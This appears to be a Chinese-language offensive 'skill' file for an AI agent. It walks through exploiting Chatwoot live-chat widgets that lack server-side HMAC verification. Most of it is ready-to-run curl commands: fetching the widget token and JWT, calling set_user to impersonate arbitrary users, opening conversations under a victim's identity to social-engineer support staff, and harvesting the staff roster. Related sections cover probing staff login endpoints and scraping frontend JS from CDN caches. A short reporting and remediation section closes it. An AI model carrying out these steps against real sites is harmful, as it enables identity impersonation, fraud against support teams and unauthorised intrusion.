---
name: chatwoot-widget-audit
description: "Use when 目标挂着 Chatwoot 在线客服，要冒充用户/读对话。"
version: 1.0.0
author: 御风
license: MIT
metadata:
  hermes:
    tags: [pentest, chatwoot, widget, idor, helpdesk]
    related_skills: [airport-mass-harvest, idor-exploitation, offensive-waf-bypass]
---

# Chatwoot Widget 审计

## When to Use

目标站主面板打死了 / 全站 502，但侧边还挂着一个 Chatwoot 客服（`chat.<域>` 或 `support.<域>`，页面标题 `Chatwoot`）。这时 widget API 往往没走主站的 WAF，是本轮唯一还活着的入口。

也适用于任何独立部署的 Chatwoot（客户支持场景），脚本在 `/api/v1/widget/*` 上跑就行。

## 第一步：指纹与路由版本

```bash
curl -sk 'https://chat.<域>/api'
# {"version":"4.19.1","timestamp":"...","queue_services":"ok","data_services":"ok"}
```

拿到版本后**先拉该 tag 的 routes.rb**，别靠猜路径和动词：

```bash
curl -s "https://raw.githubusercontent.com/chatwoot/chatwoot/v4.19.1/config/routes.rb" -o /tmp/cw_routes.rb
grep -n "namespace :widget" /tmp/cw_routes.rb
```

widget 路由组固定是这几条（4.19.x）：

```ruby
namespace :widget do
  resource  :direct_uploads, only: [:create]
  resource  :config,         only: [:create]        # ← 只有 POST，GET 一定 404
  resources :campaigns,      only: [:index]
  resources :events,         only: [:create]
  resources :messages,       only: [:index, :create, :update]
  resources :conversations,  only: [:index, :create] do
    collection { post :destroy_custom_attributes; post :set_custom_attributes
                 post :update_last_seen; post :toggle_typing; post :transcript
                 get  :toggle_status }
  end
  resource :contact, only: [:show, :update] do
    collection { post :destroy_custom_attributes; patch :set_user }   # ← 核心
  end
  resources :inbox_members, only: [:index]
  resources :labels, only: [:create, :destroy]
end
```

**GET `/api/v1/widget/config` 返 404 是正常的**（它是 create-only），不要据此判断路由不存在。这个误判会让人白跑一圈。

## 第二步：拿 website_token 和 auth_token

widget 页面的 HTML 里直接有 `websiteToken`：

```bash
curl -sk 'https://chat.<域>/widget?website_token=<任意值>' -o /tmp/wd.html
# 页面里 window.chatwootWebChannel = { websiteName: '...', websiteToken: '<24 字符>', ... }
```

然后换 `auth_token`（一个 197 字符的 JWT）：

```bash
curl -sk -X POST 'https://chat.<域>/api/v1/widget/config?website_token=<24字符>' \
  -H 'Content-Type: application/json' -d '{}'
# 200 {"website_channel_config":{...,"auth_token":"eyJhbG...",...},"contact":{...},"global_config":{...}}
```

**`X-Auth-Token` 头要填这个 JWT，不是 website_token。** 填 website_token 会得到 `{"error":"Resource could not be found"}`（39 字节），看起来像路径错，实际是令牌错。

响应里的 `contact` 是匿名访客档案（`name: small-shadow-452` 这种随机串 + `pubsub_token`）。

### 响应体分型（快速定位问题）

| 形状 | 含义 |
|---|---|
| `3378B` `<title>Page not found</title>` | 路由不存在（路径或动词错） |
| `39B` `{"error":"Resource could not be found"}` | 路由存在，但 token/scope 不匹配 |
| `200` + `{"payload":[]}` | 正常，只是没数据 |
| `429` `Retry later` | 触发了限速 |

## 第三步：set_user 冒充（核心漏洞）

```bash
# 1) 切换身份
curl -sk -X PATCH 'https://chat.<域>/api/v1/widget/contact/set_user?website_token=<24字符>' \
  -H "X-Auth-Token: <JWT>" -H 'Content-Type: application/json' \
  -d '{"identifier":"<业务侧用户标识>"}'
# 200 {"id":16,"has_email":false,"has_name":true,"has_phone_number":false}

# 2) 确认切换生效
curl -sk 'https://chat.<域>/api/v1/widget/contact?website_token=<24字符>' -H "X-Auth-Token: <JWT>"
# 200 {"id":16,...,"identifier":"<业务侧用户标识>"}
```

**判据**：`identifier_hash` 完全没传也返回 200 → 服务端 `hmac_mandatory = false` → CWE-639 授权绕过，任何人可冒充任意用户身份。

对照前端脚本确认它本该被拦住：`/assets/chatwoot-identity-v1.js` 里通常写着

```js
if (!/^<前缀>:[1-9][0-9]{0,18}$/.test(identifier)) return false;
if (!/^[a-f0-9]{64}$/.test(identifierHash))  return false;
widget.setUser(identifier, { name: ..., identifier_hash: identifierHash });
```

前端要求 HMAC-SHA256，服务端不校验 —— 这就是报告的落点。把这段前端代码和 200 响应一起放进证据。

## 第四步：把影响做实（别只停在 200）

返回 200 不等于有影响，要能证明「以别人身份产生了一条业务记录」：

```bash
curl -sk -X POST 'https://chat.<域>/api/v1/widget/conversations?website_token=<24字符>' \
  -H "X-Auth-Token: <JWT>" -H 'Content-Type: application/json' \
  -d '{"contact":{"name":"x","email":"","phone_number":""},
       "message":{"content":"hi","timestamp":"2026-01-01T00:00:00Z"},
       "custom_attributes":{}}'
# 200 {"id":30,"inbox_id":1,"status":"open",
#      "messages":[{"id":256,"content":"hi","sender":{
#         "id":16,"identifier":"<被冒充的标识>","name":"小站用户 #1"}}]}
```

`sender.identifier` 等于被冒充的身份，就说明会话是挂在别人名下的 —— 客服端看到的发送者是受害者。这一步把「授权绕过」升级成「可以冒充用户对客服社工」。

配套读接口：

```bash
curl -sk 'https://chat.<域>/api/v1/widget/inbox_members?website_token=<24字符>'
# 200 {"payload":[{"id":2,"name":"<客服名>","avatar_url":"..."}]}   ← 客服名单泄露
```

## 边界：这个洞拿不到业务库

widget API **严格按当前 contact 过滤**，这是硬限制，不要在它上面浪费时间：

- `GET /api/v1/widget/conversations` 只返回**当前 contact** 的会话；切换身份后依然为空就是这个用户真的没聊过
- `GET /api/v1/widget/messages?conversation_id=N` 也按 contact 过滤，跨会话读不到
- `conversations/{id}` 路径不存在（只有 collection 上的 `index/create`）
- contact 的 `has_email: false` 说明它是匿名访客档案，**不是**业务 users 表；枚举几万个 identifier 也拿不到邮箱

所以定位是：**冒充 + 社工 + 客服名单泄露**，不是脱库。业务库还得回主站打。清点数据量（会话总数/消息总数）可以快速判断值不值得投入——如果全实例只有几十个会话且都挂在匿名 contact 下，那就没有可读的历史记录。

## 员工侧入口（通常打不动，但值得扫一眼）

```
/auth/sign_in                  401 "Invalid login credentials"  ← 客服登录，有限速(约 5 次后 429)
/super_admin/sign_in           200 Rails 表单，要 authenticity_token + CSRF cookie
/api/v1/accounts/<id>/...      401 需登录
/platform/api/v1/accounts      401 {"error":"Invalid access_token"}  ← 要 Platform access_token，不是邮箱密码
/public/api/v1/inboxes/        404  ← 只对 API 类型 channel 开，website channel 没有 inbox_identifier
```

`/platform/api/v1/*` 要的是在 super_admin 后台签发的 access_token，没有登录接口可换，别拿邮箱密码去撞。

## 从 CDN 缓存里抢救前端

主站 502 时，静态资源往往还在 CDN 缓存里（`/assets/*.js`、`/brand/logo.png` 返 200，只有 HTML 和 API 返 502）。把 JS 拉下来能拿到完整 API 面和风控逻辑：

```bash
curl -sk 'https://<域>/assets/session-*.js' -o s.js
file s.js          # 大概率是 gzip compressed data
gunzip -c s.js > s_raw.js   # 必须解压，否则 grep 全空
python3 -c "import re;s=open('s_raw.js',encoding='utf-8',errors='replace').read();print(sorted(set(re.findall(r'\"/(?:passport|user|guest)/[a-zA-Z0-9_/-]{2,45}',s))))"
```

**gzip 这一步最容易漏**：`curl` 不加 `--compressed` 存下来的是压缩体，直接 grep 会返回零结果并让人误判「JS 里没有 API 列表」。用 `file` 先看魔数，或者一律加 `--compressed`。

从 JS 里能捞到：完整路由清单、鉴权头名（`Authorization` / `X-Auth-Token` / `X-SXZ-Pass`）、sessionStorage key 名、风控字段名。

## 报告落点

- 标题按 CWE-639 授权绕过写，不要写成「信息泄露」
- 证据链四段：前端要求 hash 的源码截图、`set_user` 无 hash 返 200、`contact` 里 identifier 已变、`conversations` 里 `sender.identifier` 是被冒充者
- 修复建议：后台 inbox → Security → 开启 HMAC（`hmac_mandatory`），并让 `set_user` 强制校验 `identifier_hash`
- 明确写清「本漏洞不影响账户密码，但可冒充用户对客服发起会话」——避免高估也避免低估
